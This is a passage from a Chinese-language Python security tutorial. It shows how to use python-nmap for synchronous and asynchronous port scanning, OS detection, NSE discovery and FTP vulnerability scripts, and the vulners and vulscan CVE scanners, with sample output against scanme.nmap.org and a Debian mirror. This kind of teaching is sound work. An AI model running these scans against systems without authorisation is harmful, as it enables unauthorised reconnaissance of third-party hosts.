    NmapScannerCSV().nmapScanCSV(host,ports)

if __name__ == "__main__":
    main()
```

在主函数中，我们管理脚本使用的参数，并调用 nmapScanCSV(host,ports) 方法，将 IP 地址和端口列表作为参数传递。在下面的输出中，我们可以看到前面脚本的执行情况：

```
$ python NmapScannerCSV.py --host 45.33.32.156 --ports 21,22,23,25,80
正在检查端口 21,22,23,25,80 ..........
[*] 正在执行命令: nmap -oX - -n -p21,22,23,25,80 45.33.32.156
host;hostname;hostname_type;protocol;port;name;state;product;extrainfo;reason;version;conf;cpe
45.33.32.156;;tcp;21;ftp;closed;;conn-refused;;3;
45.33.32.156;;tcp;22;ssh;open;;syn-ack;;3;
45.33.32.156;;tcp;23;telnet;closed;;conn-refused;;3;
45.33.32.156;;tcp;25;smtp;closed;;conn-refused;;3;
45.33.32.156;;tcp;80;http;open;;syn-ack;;3;
主机摘要 45.33.32.156
协议: ftp 端口: 21 状态: closed
协议: ssh 端口: 22 状态: open
协议: telnet 端口: 23 状态: closed
协议: smtp 端口: 25 状态: closed
协议: http 端口: 80 状态: open
```

在前面的输出中，我们可以看到正在执行的 nmap 命令以及以 CSV 格式显示的端口状态。对于每一行 CSV，它显示了关于主机、协议、端口、状态以及与端口状态相关的额外信息。例如，如果端口关闭，它会显示 conn-refused 文本；如果端口开放，它会显示 syn-ack。最后，我们根据从 CSV 中提取的信息打印出主机的摘要。

在下面的示例中，我们使用 nmap 命令来检测开放的端口并获取有关操作系统的信息。你可以在 nmap_operating_system.py 文件中找到以下代码：

```
import nmap, sys
command="nmap_operating_system.py  <IP_address>"
if len(sys.argv) == 1:
    print(command)
    sys.exit()
host = sys.argv[1]
portScanner = nmap.PortScanner()
open_ports_dict =  portScanner.scan(host, arguments="-O -v")
if open_ports_dict is not None:
    open_ports_dict = open_ports_dict.get("scan").get(host).get("tcp")
    print("开放端口-->服务")
    port_list = open_ports_dict.keys()
    for port in port_list:
        print(port, "-->",open_ports_dict.get(port)['name'])
    print("\n------------------操作系统详情------------------\n")
    print("关于被扫描主机的详情是: \t", portScanner[host]['osmatch'][0]['osclass'][0]['cpe'])
    print("操作系统系列是: \t\t", portScanner[host]['osmatch'][0]['osclass'][0]['osfamily'])
    print("操作系统类型是: \t\t\t\t", portScanner[host]['osmatch'][0]['osclass'][0]['type'])
    print("操作系统版本代号 :\t", portScanner[host]['osmatch'][0]['osclass'][0]['osgen'])
    print("操作系统供应商是:\t\t", portScanner[host]['osmatch'][0]['osclass'][0]['vendor'])
    print("检测准确度是:\t\t", portScanner[host]['osmatch'][0]['osclass'][0]['accuracy'])
```

在前面的脚本中，我们使用了 portScanner 对象的 scan() 方法，并使用 -O 标志作为参数，在执行扫描时检测操作系统。要获取有关操作系统详情的信息，我们需要访问 portScanner[host] 字典，该信息包含在 osmatch 键中。在下面的输出中，我们可以看到前面脚本的执行情况：

```
$ sudo python nmap_operating_system.py 45.33.32.156
开放端口-->服务
22 --> ssh
80 --> http
9929 --> nping-echo
31337 --> Elite

-------------------操作系统详情-------------------

关于被扫描主机的详情是:    ['cpe:/o:linux:linux_kernel:5']
操作系统系列是:             Linux
操作系统类型是:                          通用型
操作系统版本代号 :        5.X
操作系统供应商是:             Linux
检测准确度是:               95
```

在前面的输出中，我们可以看到与开放端口相关的信息以及 45.33.32.156 机器上操作系统的详细信息。

> 要执行前面的脚本，由于需要原始套接字访问权限，因此需要 sudo。在启动扫描过程时，你可能会收到以下消息：You requested a scan type which requires root privileges. QUITTING! 如果收到此消息，你需要在 Unix 操作系统上使用 sudo 执行该命令。

既然你已经了解了如何使用 python-nmap 进行同步扫描，接下来我们来解释异步模式扫描，以便同时执行多个命令。

## 实现异步扫描

虽然 `PortScanner` 类是最常用的，但也可以在脚本执行其他活动时在后台运行扫描。这可以通过 `PortScannerAsync` 类来实现：

```python
>>> def nmap_callback(host,result):
...     print(result)
...
>>> nma = nmap.PortScannerAsync()
>>> nma.scan('scanme.nmap.org',arguments="-Pn",callback=nmap_callback)
>>> nma.still_scanning()
True
>>> {'nmap': {'command_line': 'nmap -oX - -Pn 45.33.32.156', 'scaninfo': {'tcp': {'method': 'connect'}}, 'scanstats': {'timestr': 'Wed Jan 11 22:39:28 2023', 'elapsed': '48.25', 'uphosts': '1', 'downhosts': '0', 'totalhosts': '1'}}, 'scan': {'45.33.32.156': {'hostnames': [{'name': 'scanme.nmap.org', 'type': 'PTR'}], 'addresses': {'ipv4': '45.33.32.156'}, 'vendor': {}, 'status': {'state': 'up', 'reason': 'user-set'}, 'tcp': {22: {'state': 'open', 'reason': 'syn-ack', 'name': 'ssh', 'product': '', 'version': '', 'extrainfo': '', 'conf': '3', 'cpe': ''}, 80: {'state': 'open', 'reason': 'syn-ack', 'name': 'http', 'product': '', 'version': '', 'extrainfo': '', 'conf': '3', 'cpe': ''}, 9929: {'state': 'open', 'reason': 'syn-ack', 'name': 'nping-echo', 'product': '', 'version': '', 'extrainfo': '', 'conf': '3', 'cpe': ''}, 31337: {'state': 'open', 'reason': 'syn-ack', 'name': 'Elite', 'product': '', 'version': '', 'extrainfo': '', 'conf': '3', 'cpe': ''}}}}}
```

在下面的示例中，执行扫描时，我们可以指定一个额外的 `callback` 参数，在其中定义返回函数，该函数将在扫描结束时执行。你可以在 `PortScannerAsync.py` 文件中找到以下代码：

```python
import nmap
portScannerAsync = nmap.PortScannerAsync()
def callback_result(host, scan_result):
    print(host, scan_result)
portScannerAsync.scan(hosts='scanme.nmap.org', arguments='-p 21',
    callback=callback_result)
portScannerAsync.scan(hosts='scanme.nmap.org', arguments='-p 22',
    callback=callback_result)
portScannerAsync.scan(hosts='scanme.nmap.org', arguments='-p 23',
    callback=callback_result)
portScannerAsync.scan(hosts='scanme.nmap.org', arguments='-p 80',
    callback=callback_result)
while portScannerAsync.still_scanning():
    print("Scanning >>>")
    portScannerAsync.wait(5)
```

在前面的脚本中，我们定义了一个 `callback_result()` 函数，当 Nmap 使用指定的参数完成扫描过程时，该函数将被执行。定义的 `while` 循环在扫描过程仍在进行时执行。执行结果可能如下所示：

```
$ python PortScannerAsync.py
Scanning >>>
45.33.32.156 {'nmap': {'command_line': 'nmap -oX - -p 21 45.33.32.156',
'scaninfo': {'tcp': {'method': 'connect', 'services': '21'}}, 'scanstats':
{'timestr': 'Thu Oct  1 23:11:55 2020', 'elapsed': '0.38', 'uphosts':
'1', 'downhosts': '0', 'totalhosts': '1'}}, 'scan': {'45.33.32.156':
{'hostnames': [{'name': 'scanme.nmap.org', 'type': 'PTR'}], 'addresses':
{'ipv4': '45.33.32.156'}, 'vendor': {}, 'status': {'state': 'up',
'reason': 'conn-refused'}, 'tcp': {21: {'state': 'closed', 'reason':
'conn-refused', 'name': 'ftp', 'product': '', 'version': '', 'extrainfo':
'', 'conf': '3', 'cpe': ''}}}}}
45.33.32.156 {'nmap': {'command_line': 'nmap -oX - -p 23 45.33.32.156',
'scaninfo': {'tcp': {'method': 'connect', 'services': '23'}}, 'scanstats':
{'timestr': 'Thu Oct  1 23:11:55 2020', 'elapsed': '0.38', 'uphosts':
'1', 'downhosts': '0', 'totalhosts': '1'}}, 'scan': {'45.33.32.156':
{'hostnames': [{'name': 'scanme.nmap.org', 'type': 'PTR'}], 'addresses':
{'ipv4': '45.33.32.156'}, 'vendor': {}, 'status': {'state': 'up',
'reason': 'syn-ack'}, 'tcp': {23: {'state': 'closed', 'reason': 'conn-
refused', 'name': 'telnet', 'product': '', 'version': '', 'extrainfo': '',
'conf': '3', 'cpe': ''}}}}}
```

在前面的输出中，我们可以看到每个端口的结果不一定按顺序返回。在下面的示例中，我们实现了一个 `NmapScannerAsync` 类，它允许我们使用作为参数传递的 IP 地址和端口列表执行异步扫描。你可以在 `NmapScannerAsync.py` 文件中找到以下代码：

```python
import nmap
import argparse
def callbackResult(host, scan_result):
    #print(host, scan_result)
    port_state = scan_result['scan'][host]['tcp']
    print("Command line:"+ scan_result['nmap']['command_line'])
    for key, value in port_state.items():
        print('Port {0} --> {1}'.format(key, value))
```

在前面的代码中，我们定义了一个 `callback_result()` 方法，当 Nmap 完成扫描过程时执行。此函数显示有关执行的命令以及我们正在分析的每个端口状态的信息。

在下面的代码中，我们实现了 `NmapScannerAsync` 类，它包含用于初始化 `portScannerAsync` 的 `init` 方法构造函数、在扫描过程中调用的 `scanning()` 方法，以及包含扫描过程的 `nmapScanAsync()` 方法：

```python
class NmapScannerAsync:
    def __init__(self):
        self.portScannerAsync = nmap.PortScannerAsync()
    def scanning(self):
        while self.portScannerAsync.still_scanning():
            print("Scanning >>>")
            self.portScannerAsync.wait(5)
    def nmapScanAsync(self, hostname, port):
        try:
            print("Checking port "+ port +" ...........")
            self.portScannerAsync.scan(hostname, arguments="-A -sV -p"+port ,callback=callbackResult)
            self.scanning()
        except Exception as exception:
            print("Error to connect with " + hostname + " for port scanning",str(exception))
```

在前面的代码中，我们可以看到 `NmapScannerAsync` 类中的 `nmapScanAsync(self, hostname, port)` 方法，它检查作为参数传递的每个端口，并在完成对该端口的扫描时调用 `callbackResult` 函数。

以下代码代表我们的主程序，它请求主机和端口作为参数，并为用户输入的每个要扫描的端口调用 `nmapScanAsync(host,port)` 函数：

```python
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description='Asynchronous Nmap scanner')
    parser.add_argument("--host", dest="host", help="target IP / domain", required=True)
    parser.add_argument("-ports", dest="ports", help="Please, specify the target port(s) separated by comma[80,8080 by default]", default="80,8080")
    parsed_args = parser.parse_args()
    port_list = parsed_args.ports.split(',')
    host = parsed_args.host
    for port in port_list:
        NmapScannerAsync().nmapScanAsync(host, port)
```

现在我们可以使用以下主机和端口参数执行 `NmapScannerAsync.py` 脚本：

```
$ python NmapScannerAsync.py --host scanme.nmap.org -ports 21,22,23,25,80
Checking port 21 ...........
Checking port 22 ...........
Scanning >>>
Scanning >>>
Command line:nmap -oX - -A -sV -p22 45.33.32.156
Port 22 --> {'state': 'open', 'reason': 'syn-ack', 'name': 'ssh', 'product': 'OpenSSH', 'version': '6.6.1p1 Ubuntu 2ubuntu2.13', 'extrainfo': 'Ubuntu Linux; protocol 2.0', 'conf': '10', 'cpe': 'cpe:/o:linux:linux_kernel', 'script': {'ssh-hostkey': '\n  1024 ac:00:a0:1a:82:ff:cc:55:99:dc:67:2b:34:97:6b:75 (DSA)\n  2048 20:3d:2d:44:62:2a:b0:5a:9d:b5:b3:05:14:c2:a6:b2 (RSA)\n  256 96:02:bb:5e:57:54:1c:4e:45:2f:56:4c:4a:24:b2:57 (ECDSA)\n  256 33:fa:91:0f:e0:e1:7b:1f:6d:05:a2:b0:f1:54:41:56 (EdDSA)'}}
Checking port 23 ...........
Checking port 25 ...........
Scanning >>>
Command line:nmap -oX - -A -sV -p25 45.33.32.156
Port 25 --> {'state': 'closed', 'reason': 'conn-refused', 'name': 'smtp',
'product': '', 'version': '', 'extrainfo': '', 'conf': '3', 'cpe': ''}
Checking port 80 ..........
Scanning >>>
Command line:nmap -oX - -A -sV -p80 45.33.32.156
Port 80 --> {'state': 'open', 'reason': 'syn-ack', 'name': 'http',
'product': 'Apache httpd', 'version': '2.4.7', 'extrainfo': '(Ubuntu)',
'conf': '10', 'cpe': 'cpe:/a:apache:http_server:2.4.7', 'script': {'http-
server-header': 'Apache/2.4.7 (Ubuntu)', 'http-title': 'Go ahead and
ScanMe!'}}
```

从前面的执行结果来看，我们可以看到该过程分析了通过参数传递的端口，并且对于每个扫描的端口，它都显示了有关执行的命令以及字典格式的结果信息。例如，它返回端口 22 和 80 是开放的，并且在字典返回的 `extrainfo` 属性中，你可以看到与在每个端口上执行服务的服务器相关的信息。

使用异步的主要优势在于，扫描结果不一定按照我们启动端口扫描的顺序返回，我们不能期望结果像同步扫描时那样按相同顺序返回。

除了 `PortScanner` 和 `PortScannerAsync` 类之外，还有另一个类允许你使用 Nmap 执行扫描，这次是以渐进的方式。`PortScannerYield` 类提供了执行 Nmap 扫描并返回该工具生成的每个结果的能力。当分析完整的网络环境并且你不想等到扫描完成才查看结果，而是希望在 Nmap 生成信息时逐步查看结果时，这会很有用。

```python
>>> nmy = nmap.PortScannerYield()
>>> for progress in nmy.scan('scanme.nmap.org',arguments="-Pn"):
...     print(progress)
...'
('45.33.32.156', {'nmap': {'command_line': 'nmap -oX - -Pn 45.33.32.156',
'scaninfo': {'tcp': {'method': 'connect'}}, 'scanstats': {'timestr': 'Wed
Jan 11 22:51:22 2023', 'elapsed': '41.75', 'uphosts': '1', 'downhosts':
'0', 'totalhosts': '1'}}, 'scan': {'45.33.32.156': {'hostnames': [{'name':
'scanme.nmap.org', 'type': 'PTR'}], 'addresses': {'ipv4': '45.33.32.156'},
'vendor': {}, 'status': {'state': 'up', 'reason': 'user-set'}, 'tcp':
{22: {'state': 'open', 'reason': 'syn-ack', 'name': 'ssh', 'product': '',
```

'version': '', 'extrainfo': '', 'conf': '3', 'cpe': ''}, 80: {'state': 'open', 'reason': 'syn-ack', 'name': 'http', 'product': '', 'version': '', 'extrainfo': '', 'conf': '3', 'cpe': ''}, 9929: {'state': 'open', 'reason': 'syn-ack', 'name': 'nping-echo', 'product': '', 'version': '', 'extrainfo': '', 'conf': '3', 'cpe': ''}, 31337: {'state': 'open', 'reason': 'syn-ack', 'name': 'Elite', 'product': '', 'version': '', 'extrainfo': '', 'conf': '3', 'cpe': ''}}}})

既然你已经了解了如何使用 python-nmap 的不同扫描模式，接下来让我们继续解释如何执行 nmap 来发现服务和漏洞。

## 使用 Nmap 脚本发现服务和漏洞

在本节中，我们将学习如何发现服务，以及执行高级操作来收集目标信息并检测 FTP 服务中的漏洞。

## 执行 Nmap 脚本以发现服务

Nmap 是一款用于执行网络和服务扫描的卓越工具，但在其众多功能中，有一些非常值得注意，例如 **Nmap 脚本引擎 (NSE)**。

Nmap 凭借其强大的 Lua 脚本引擎，使你能够执行漏洞扫描。通过这种方式，我们还可以运行更复杂的例程，从而筛选关于特定目标的信息。

Nmap 提供了多个脚本，可以帮助识别服务，并有可能利用发现的漏洞。每个脚本都可以使用 `-script` 选项调用：

- **Auth**：执行所有可用的认证脚本
- **Default**：默认执行工具的基础脚本
- **Discovery**：从目标或受害者处检索信息
- **External**：使用外部资源的脚本
- **Intrusive**：使用被认为对受害者或目标具有侵入性的脚本
- **Malware**：检查是否存在由恶意代码或后门打开的连接
- **Safe**：执行非侵入性脚本
- **Vuln**：发现最知名的漏洞
- **All**：执行所有具有 NSE 扩展名的可用脚本

在 Unix 操作系统上，脚本通常位于 `/usr/share/nmap/scripts` 路径。这些脚本允许编程例程在给定主机中查找可能的漏洞。可用的脚本可以在 https://nmap.org/nsedoc/scripts 找到。

在下面的示例中，我们使用 `--script` 选项执行 nmap 命令进行 banner 抓取（banner），以获取有关服务器上运行的服务的信息：

```
$ sudo nmap -sSV --script=banner scanme.nmap.org
Nmap scan report for scanme.nmap.org (45.33.32.156)
Host is up (0.18s latency).
Other addresses for scanme.nmap.org (not scanned):
2600:3c01::f03c:91ff:fe18:bb2f
Not shown: 961 closed ports, 33 filtered ports
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
|_banner: SSH-2.0-OpenSSH_6.6.1p1 Ubuntu-2ubuntu2.13
80/tcp   open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-server-header: Apache/2.4.7 (Ubuntu)
2000/tcp open  tcpwrapped
5060/tcp open  tcpwrapped
9929/tcp open  nping-echo Nping echo
| banner: \x01\x01\x00\x18>\x95}\xA4_\x18d\xED\x00\x00\x00\x00\xD5\xBA\x8
|_6s\x97%\x17\xC2\x81\x01\xA5R\xF7\x89\xF4x\x02\xBAm\xCCA\xE3\xAD{\xBA...
31337/tcp open  tcpwrapped
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

在上一个命令的输出中，我们可以看到开放的端口，并且对于每个端口，它都返回有关服务版本和正在运行的操作系统的信息。Nmap 包含的另一个有趣的脚本是 **discovery**，它让我们能够了解有关正在分析的服务器上运行的服务的更多信息。

discovery 类别包含不同的脚本。我们可以通过以下 URL 了解它们：https://nmap.org/nsedoc/categories/discovery.html。

```
$ sudo nmap --script discovery scanme.nmap.org
Pre-scan script results:
| targets-asn:
|_  targets-asn.asn is a mandatory parameter
Nmap scan report for scanme.nmap.org (45.33.32.156)
Host is up (0.17s latency).
Other addresses for scanme.nmap.org (not scanned):
2600:3c01::f03c:91ff:fe18:bb2f
All 1000 scanned ports on scanme.nmap.org (45.33.32.156) are filtered
Host script results:
| asn-query:
| BGP: 45.33.32.0/24 and 45.33.32.0/19 | Country: US
| Origin AS: 63949 - LINODE-AP Linode, LLC, US
|_ Peer AS: 1299 2914 3257
| dns-brute:
| DNS Brute-force hostnames:
| ipv6.nmap.org - 2600:3c01:0:0:f03c:91ff:fe70:d085
| chat.nmap.org - 45.33.32.156
| chat.nmap.org - 2600:3c01:0:0:f03c:91ff:fe18:bb2f
| *AAAA: 2600:3c01:0:0:f03c:91ff:fe98:ff4e
|_ *A: 45.33.49.119
...
```

在 discovery 命令的输出中，我们可以看到它如何执行 dns-brute 进程以获取有关子域及其 IP 地址的信息。

如果我们对 discovery 类别中的某个特定脚本感兴趣，可以执行以下命令：

```
$ sudo nmap --script dns-brute scanme.nmap.org
```

我们还可以使用 nmap 脚本获取有关公钥以及服务器在 SSH 端口 22 上支持的加密算法的更多信息：

```
$ sudo nmap -sSV -p22 --script ssh-hostkey scanme.nmap.org
PORT STATE SERVICE VERSION
22/tcp open ssh OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
| 1024 ac:00:a0:1a:82:ff:cc:55:99:dc:67:2b:34:97:6b:75 (DSA)
| 2048 20:3d:2d:44:62:2a:b0:5a:9d:b5:b3:05:14:c2:a6:b2 (RSA)
| 256 96:02:bb:5e:57:54:1c:4e:45:2f:56:4c:4a:24:b2:57 (ECDSA)
|_ 256 33:fa:91:0f:e0:e1:7b:1f:6d:05:a2:b0:f1:54:41:56 (EdDSA)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
$ sudo nmap -sSV -p22 --script ssh2-enum-algos scanme.nmap.org
PORT STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
| ssh2-enum-algos:
|   kex_algorithms: (8)
|         curve25519-sha256@libssh.org
|         ecdh-sha2-nistp256
|         ecdh-sha2-nistp384
|         ecdh-sha2-nistp521
|         diffie-hellman-group-exchange-sha256
|         diffie-hellman-group-exchange-sha1
|         diffie-hellman-group14-sha1
|         diffie-hellman-group1-sha1
|   server_host_key_algorithms: (4)
|         ssh-rsa
|         ssh-dss
|         ecdsa-sha2-nistp256
|         ssh-ed25519
| ...
```

执行的结果显示了位于 scanme.nmap.org 域名上端口 22 的 SSH 服务器所支持的算法相关信息。

既然你已经了解了如何使用 nmap 脚本进行发现并获取有关特定服务的更多信息，接下来让我们继续执行 Nmap 脚本以发现漏洞。

## 执行 Nmap 脚本以发现漏洞

Nmap 提供了一些脚本，用于检测端口 21 上 FTP 服务中的漏洞。例如，我们可以使用 `ftp-anon` 脚本来检测 FTP 服务是否允许匿名认证，而无需输入用户名和密码。在下面的示例中，我们看到如何在 FTP 服务器上进行匿名连接：

```
$ sudo nmap -sSV -p21 --script ftp-anon ftp.be.debian.org
PORT   STATE SERVICE VERSION
21/tcp open  ftp     ProFTPD
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| lrwxrwxrwx   1 ftp      ftp             16 May 14  2011 backports.org -> /backports.org/debian-backports
| drwxr-xr-x   9 ftp      ftp          4096 Jul 22 14:47 debian
| drwxr-sr-x   5 ftp      ftp          4096 Mar 13  2016 debian-backports
| drwxr-xr-x   5 ftp      ftp         4096 Jul 19 01:21 debian-cd
| drwxr-xr-x   7 ftp      ftp         4096 Jul 22 12:32 debian-security
| drwxr-sr-x   5 ftp      ftp         4096 Jan  5  2012 debian-volatile
| drwxr-xr-x   5 ftp      ftp         4096 Oct 13  2006 ftp.irc.org
| -rw-r--r--   1 ftp      ftp          419 Nov 17  2017 HEADER.html
| drwxr-xr-x  10 ftp      ftp         4096 Jul 22 14:05 pub
| drwxr-xr-x  20 ftp      ftp         4096 Jul 22 15:14 video.fosdem.org
|_rw-r--r--   1 ftp      ftp          377 Nov 17  2017 welcome.msg
```

在下面的脚本中，我们将异步查询为 FTP 服务定义的脚本，每次收到响应时，`callbackFTP` 函数将被执行，为我们提供有关此服务的更多信息。你可以在 `NmapScannerAsyncFTP.py` 文件中找到以下代码：

```
import nmap
import argparse
def callbackFTP(host, result):
    try:
        script = result['scan'][host]['tcp'][21]['script']
        print("Command line"+ result['nmap']['command_line'])
        for key, value in script.items():
            print('Script {0} --> {1}'.format(key, value))
    except KeyError:
        pass
class NmapScannerAsyncFTP:
    def __init__(self):
        self.portScanner = nmap.PortScanner()
        self.portScannerAsync = nmap.PortScannerAsync()
    def scanning(self):
        while self.portScannerAsync.still_scanning():
            print("Scanning >>>")
            self.portScannerAsync.wait(10)
```

在前面的代码中，我们定义了 `callbackFTP` 函数，该函数在 nmap 扫描过程针对特定脚本完成时执行。以下方法检查作为参数传递的端口，并异步启动与 FTP 相关的 Nmap 脚本。如果检测到端口 21 开放，那么我们将运行与 FTP 服务对应的 nmap 脚本：

```
def nmapScanAsync(self, hostname, port):
    try:
```

print("正在检查端口 " + port + " ..........")
self.portScanner.scan(hostname, port)
self.state = self.portScanner[hostname]['tcp'][int(port)]['state']
print(" [+] " + hostname + " tcp/" + port + " " + self.state)
# 检查FTP服务
if (port == '21') and self.portScanner[hostname]['tcp'][int(port)]['state'] == 'open':
    print('使用nmap脚本检查ftp端口......')
    print('检查 ftp-anon.nse .....')
    self.portScannerAsync.scan(hostname, arguments="-A -sV -p21 --script ftp-anon.nse", callback=callbackFTP)
    self.scanning()

在前面代码的第一部分中，我们正在异步执行与检测FTP服务漏洞相关的脚本。我们使用ftp-anon.nse脚本开始检查FTP服务器的匿名登录。

在代码的下一部分中，我们继续执行其他脚本，例如ftp-bounce.nse、ftp-libopie.nse、ftp-proftpd-backdoor.nse和ftp-vsftpd-backdoor.nse，这些脚本允许根据FTP服务的版本测试特定漏洞：

```
print('检查 ftp-bounce.nse  .....')
self.portScannerAsync.scan(hostname, arguments="-A -sV -p21 --script ftp-bounce.nse", callback=callbackFTP)
self.scanning()
print('检查 ftp-libopie.nse  .....')
self.portScannerAsync.scan(hostname, arguments="-A -sV -p21 --script ftp-libopie.nse", callback=callbackFTP)
self.scanning()
print('检查 ftp-proftpd-backdoor.nse  .....')
self.portScannerAsync.scan(hostname, arguments="-A -sV -p21 --script ftp-proftpd-backdoor.nse", callback=callbackFTP)
self.scanning()
print('检查 ftp-vsftpd-backdoor.nse  .....')
self.portScannerAsync.scan(hostname, arguments="-A -sV -p21 --script ftp-vsftpd-backdoor.nse", callback=callbackFTP)
self.scanning()
except Exception as exception:
    print("连接 " + hostname + " 进行端口扫描时出错", str(exception))
```

这可能是前面脚本的执行结果，我们正在测试ftp.be.debian.org域名的IP地址：

```
$ python NmapScannerAsyncFTP.py --host 195.234.45.114
正在检查端口 21 ..........
[+] 195.234.45.114 tcp/21 open
使用nmap脚本检查ftp端口......
检查 ftp-anon.nse ....
正在扫描 >>>
正在扫描 >>>
命令行 nmap -oX - -A -sV -p21 --script ftp-anon.nse 195.234.45.114
脚本 ftp-anon --> 允许匿名FTP登录 (FTP code 230)
lrwxrwxrwx 1 ftp ftp 16 May 14 2011 backports.org -> /backports.org/debian-backports
drwxr-xr-x 9 ftp ftp 4096 Oct 1 14:44 debian
drwxr-sr-x 5 ftp ftp 4096 Mar 13 2016 debian-backports
drwxr-xr-x 5 ftp ftp 4096 Sep 27 06:17 debian-cd
drwxr-xr-x 7 ftp ftp 4096 Oct 1 16:32 debian-security
drwxr-sr-x 5 ftp ftp 4096 Jan 5 2012 debian-volatile
drwxr-xr-x 5 ftp ftp 4096 Oct 13 2006 ftp.irc.org
-rw-r--r-- 1 ftp ftp 419 Nov 17 2017 HEADER.html
drwxr-xr-x 10 ftp ftp 4096 Oct 1 16:06 pub
drwxr-xr-x 20 ftp ftp 4096 Oct 1 17:14 video.fosdem.org
-rw-r--r-- 1 ftp ftp 377 Nov 17 2017 welcome.msg
检查 ftp-bounce.nse ....
```

执行结果中，我们可以看到与端口21相关的信息以及与FTP服务相关的nmap脚本的执行情况。执行这些脚本返回的信息可用于我们正在测试的服务的后渗透阶段或漏洞发现过程。

既然你已经知道如何使用nmap模块来检测服务和漏洞，接下来让我们继续使用nmap-vulners脚本来发现漏洞。

## 使用Nmap-vulners脚本检测漏洞

最著名的漏洞扫描器之一是Nmap-vulners。让我们看看如何设置这个工具以及如何运行基本的CVE扫描。NSE会搜索HTTP响应以识别给定脚本的CPE。首先，我们从GitHub仓库下载源代码。

```
$ git clone https://github.com/vulnersCom/nmap-vulners.git
```

然后，我们必须将下载的文件复制到存储nmap脚本的文件夹中。对于基于Linux的操作系统，它们通常位于路径/usr/share/nmap/scripts/下：

```
$ sudo mv /home/linux/Downloads/nmap-vulners-master/*.* /usr/share/nmap/scripts/
```

建议读者查阅仓库中的README文件，以获取特定操作系统的说明。

这样，我们就可以使用以下命令执行vulners脚本：

```
$ nmap -sV --script vulners scanme.nmap.org -p22,80,3306
PORT     STATE  SERVICE VERSION
22/tcp   open   ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
| vulners:
|     cpe:/a:openbsd:openssh:6.6.1p1:
|         CVE-2015-5600   8.5     https://vulners.com/cve/CVE-2015-5600
|         CVE-2015-6564   6.9     https://vulners.com/cve/CVE-2015-6564
|         CVE-2018-15919  5.0     https://vulners.com/cve/CVE-2018-15919
|         CVE-2021-41617  4.4     https://vulners.com/cve/CVE-2021-41617
|         CVE-2020-14145  4.3     https://vulners.com/cve/CVE-2020-14145
|         CVE-2015-5352   4.3     https://vulners.com/cve/CVE-2015-5352
|_        CVE-2015-6563   1.9     https://vulners.com/cve/CVE-2015-6563
80/tcp   open   http    Apache httpd 2.4.7 ((Ubuntu))
|_http-server-header: Apache/2.4.7 (Ubuntu)
| vulners:
|     cpe:/a:apache:http_server:2.4.7:
|         CVE-2022-31813  7.5     https://vulners.com/cve/CVE-2022-31813
|         CVE-2022-23943  7.5     https://vulners.com/cve/CVE-2022-23943
|         CVE-2022-22720  7.5     https://vulners.com/cve/CVE-2022-22720
|         CVE-2021-44790  7.5     https://vulners.com/cve/CVE-2021-44790
|         CVE-2021-39275  7.5     https://vulners.com/cve/CVE-2021-39275
|         CVE-2021-26691  7.5     https://vulners.com/cve/CVE-2021-26691
|         CVE-2017-7679   7.5     https://vulners.com/cve/CVE-2017-7679
|         CVE-2017-3167   7.5     https://vulners.com/cve/CVE-2017-3167
|         CNVD-2022-73123 7.5     https://vulners.com/cnvd/CNVD-2022-73123
|         CNVD-2022-03225 7.5     https://vulners.com/cnvd/CNVD-2022-03225
|         CNVD-2021-102386 7.5    https://vulners.com/cnvd/CNVD-2021-102386
......
```

vulners脚本的所有执行逻辑都在vulners.nse文件中，该文件位于https://github.com/vulnersCom/nmap-vulners/blob/master/vulners.nse仓库中，并已复制到nmap脚本文件夹。我们可以编写一个Python脚本来执行前面的命令，并使用communicate()方法获取命令的输出。你可以在nmap_vulners.py文件中找到以下代码：

```
import subprocess
p = subprocess.Popen(["nmap", "-sV", "--script", "vulners", "scanme.nmap.org", "-p22,80,3306"], stdout=subprocess.PIPE)
(output, err) = p.communicate()
output = output.decode('utf-8').strip()
print(output)
```

既然你已经知道如何使用vulners脚本，接下来让我们继续使用vulscan脚本来发现服务和漏洞。

## 使用Nmap-vulscan脚本检测漏洞

Vulscan (https://github.com/scipag/vulscan) 是一个NSE脚本，它协助Nmap基于服务和版本检测来检测目标上的漏洞。首先，我们从GitHub仓库下载源代码：

```
$ git clone https://github.com/scipag/vulscan scipag_vulscan
```

然后，我们必须将下载的文件复制到存储nmap脚本的文件夹中。对于基于Linux的操作系统，它们通常位于路径/usr/share/nmap/scripts/下：

```
$ sudo mv /home/linux/Downloads/scipag_vulscan/*.* /usr/share/nmap/scripts/vulscan/
```

例如，Nmap选项-sV允许进行服务版本检测，用于识别系统中检测到的漏洞的潜在利用：

```
$ nmap -sV --script=vulscan/vulscan.nse scanme.nmap.org -p 22,80
PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
| vulscan: VulDB - https://vuldb.com:
| [12724] OpenSSH up to 6.6 Fingerprint Record Check sshconnect.c verify_host_key privilege escalation
| 
| MITRE CVE - https://cve.mitre.org:
| [CVE-2012-5975] The SSH USERAUTH CHANGE REQUEST feature in SSH Tectia Server 6.0.4 through 6.0.20, 6.1.0 through 6.1.12, 6.2.0 through 6.2.5, and 6.3.0 through 6.3.2 on UNIX and Linux, when old-style password authentication is enabled, allows remote attackers to bypass authentication via a crafted session involving entry of blank passwords, as demonstrated by a root login session from a modified OpenSSH client with an added input_userauth_passwd_changereq call in sshconnect2.c.
| [CVE-2012-5536] A certain Red Hat build of the pam_ssh_agent_auth module on Red Hat Enterprise Linux (RHEL) 6 and Fedora Rawhide calls the glibc error function instead of the error function in the OpenSSH codebase, which allows local users to obtain sensitive information from process memory or possibly gain privileges via crafted use of an application that relies on this module, as demonstrated by su and sudo.
| [CVE-2010-5107] The default configuration of OpenSSH through 6.1 enforces a fixed time limit between establishing a TCP connection and completing a login, which makes it easier for remote attackers to cause a denial of service (connection-slot exhaustion) by periodically making many new TCP connections.
